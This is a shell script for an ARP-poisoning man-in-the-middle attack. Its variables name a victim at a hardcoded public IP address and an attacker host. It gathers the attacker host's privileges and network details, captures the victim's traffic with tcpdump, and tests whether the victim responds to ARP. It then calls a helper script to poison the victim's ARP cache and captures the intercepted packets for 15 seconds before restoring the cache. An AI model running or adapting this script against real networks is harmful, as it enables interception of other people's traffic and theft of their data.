#!/bin/sh
set +e

export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
VICTIM_IP="5.129.228.230"
ATTACKER_IP="$(ip -4 -o addr show dev eth0 | awk '{print $4}' | cut -d/ -f1 | head -1)"

echo "=== L2_PHASE3_BEGIN ==="
date -u
hostname
id
grep -E '^(CapInh|CapPrm|CapEff|CapBnd|NoNewPrivs|Seccomp)' /proc/self/status 2>/dev/null
ip -o addr 2>/dev/null
ip route 2>/dev/null
ip neigh 2>/dev/null
cat /sys/class/net/eth0/address 2>/dev/null
python3 /l2_phase3.py info

echo "=== L2_BASELINE_CAPTURE_BEGIN victim=$VICTIM_IP attacker=$ATTACKER_IP ==="
rm -f /tmp/l2_base.pcap /tmp/l2_base.err /tmp/l2_arp.pcap /tmp/l2_arp.err /tmp/l2_poison.pcap /tmp/l2_poison.err
tcpdump -i eth0 -nn -s 0 -U -w /tmp/l2_base.pcap "host $VICTIM_IP" 2>/tmp/l2_base.err &
TPID=$!
sleep 8
kill -INT "$TPID" 2>/dev/null
wait "$TPID" 2>/dev/null
sleep 1
echo "BASELINE_STDERR="
cat /tmp/l2_base.err 2>/dev/null
echo "BASELINE_PACKETS=$(tcpdump -nn -r /tmp/l2_base.pcap 2>/dev/null | wc -l)"
tcpdump -nn -tttt -e -r /tmp/l2_base.pcap 2>/dev/null | head -40
echo "=== L2_BASELINE_CAPTURE_END ==="

echo "=== L2_ARP_REACHABILITY_BEGIN ==="
tcpdump -i eth0 -nn -s 0 -U -w /tmp/l2_arp.pcap "arp host $VICTIM_IP or arp host $ATTACKER_IP" 2>/tmp/l2_arp.err &
APID=$!
sleep 1
python3 /l2_phase3.py broadcast-request
sleep 3
kill -INT "$APID" 2>/dev/null
wait "$APID" 2>/dev/null
sleep 1
cat /tmp/l2_arp.err 2>/dev/null
echo "ARP_CAPTURE_PACKETS=$(tcpdump -nn -r /tmp/l2_arp.pcap 2>/dev/null | wc -l)"
python3 /l2_phase3.py check-arp /tmp/l2_arp.pcap > /tmp/l2_check.txt 2>&1
cat /tmp/l2_check.txt
REPLY="$(sed -n 's/^VICTIM_ARP_REPLY=//p' /tmp/l2_check.txt | tail -1)"
echo "VICTIM_ARP_REPLY_FLAG=$REPLY"
echo "=== L2_ARP_REACHABILITY_END ==="

if [ "$REPLY" = "1" ]; then
    echo "=== L2_POISON_TEST_BEGIN ==="
    tcpdump -i eth0 -nn -s 0 -U -w /tmp/l2_poison.pcap "host $VICTIM_IP or arp host $VICTIM_IP or arp host $ATTACKER_IP" 2>/tmp/l2_poison.err &
    PPID2=$!
    sleep 1
    python3 /l2_phase3.py poison
    sleep 15
    python3 /l2_phase3.py restore
    sleep 3
    kill -INT "$PPID2" 2>/dev/null
    wait "$PPID2" 2>/dev/null
    sleep 1
    echo "POISON_STDERR="
    cat /tmp/l2_poison.err 2>/dev/null
    echo "POISON_CAPTURED_PACKETS=$(tcpdump -nn -r /tmp/l2_poison.pcap 2>/dev/null | wc -l)"
    echo "POISON_VICTIM_IP_PACKETS=$(tcpdump -nn -r /tmp/l2_poison.pcap 2>/dev/null "host $VICTIM_IP" | wc -l)"
    tcpdump -nn -tttt -e -r /tmp/l2_poison.pcap 2>/dev/null | head -80
    echo "=== L2_POISON_TEST_END ==="
else
    echo "=== L2_POISON_TEST_SKIPPED_NO_VICTIM_ARP_REPLY ==="
fi

echo "=== L2_PHASE3_DONE ==="
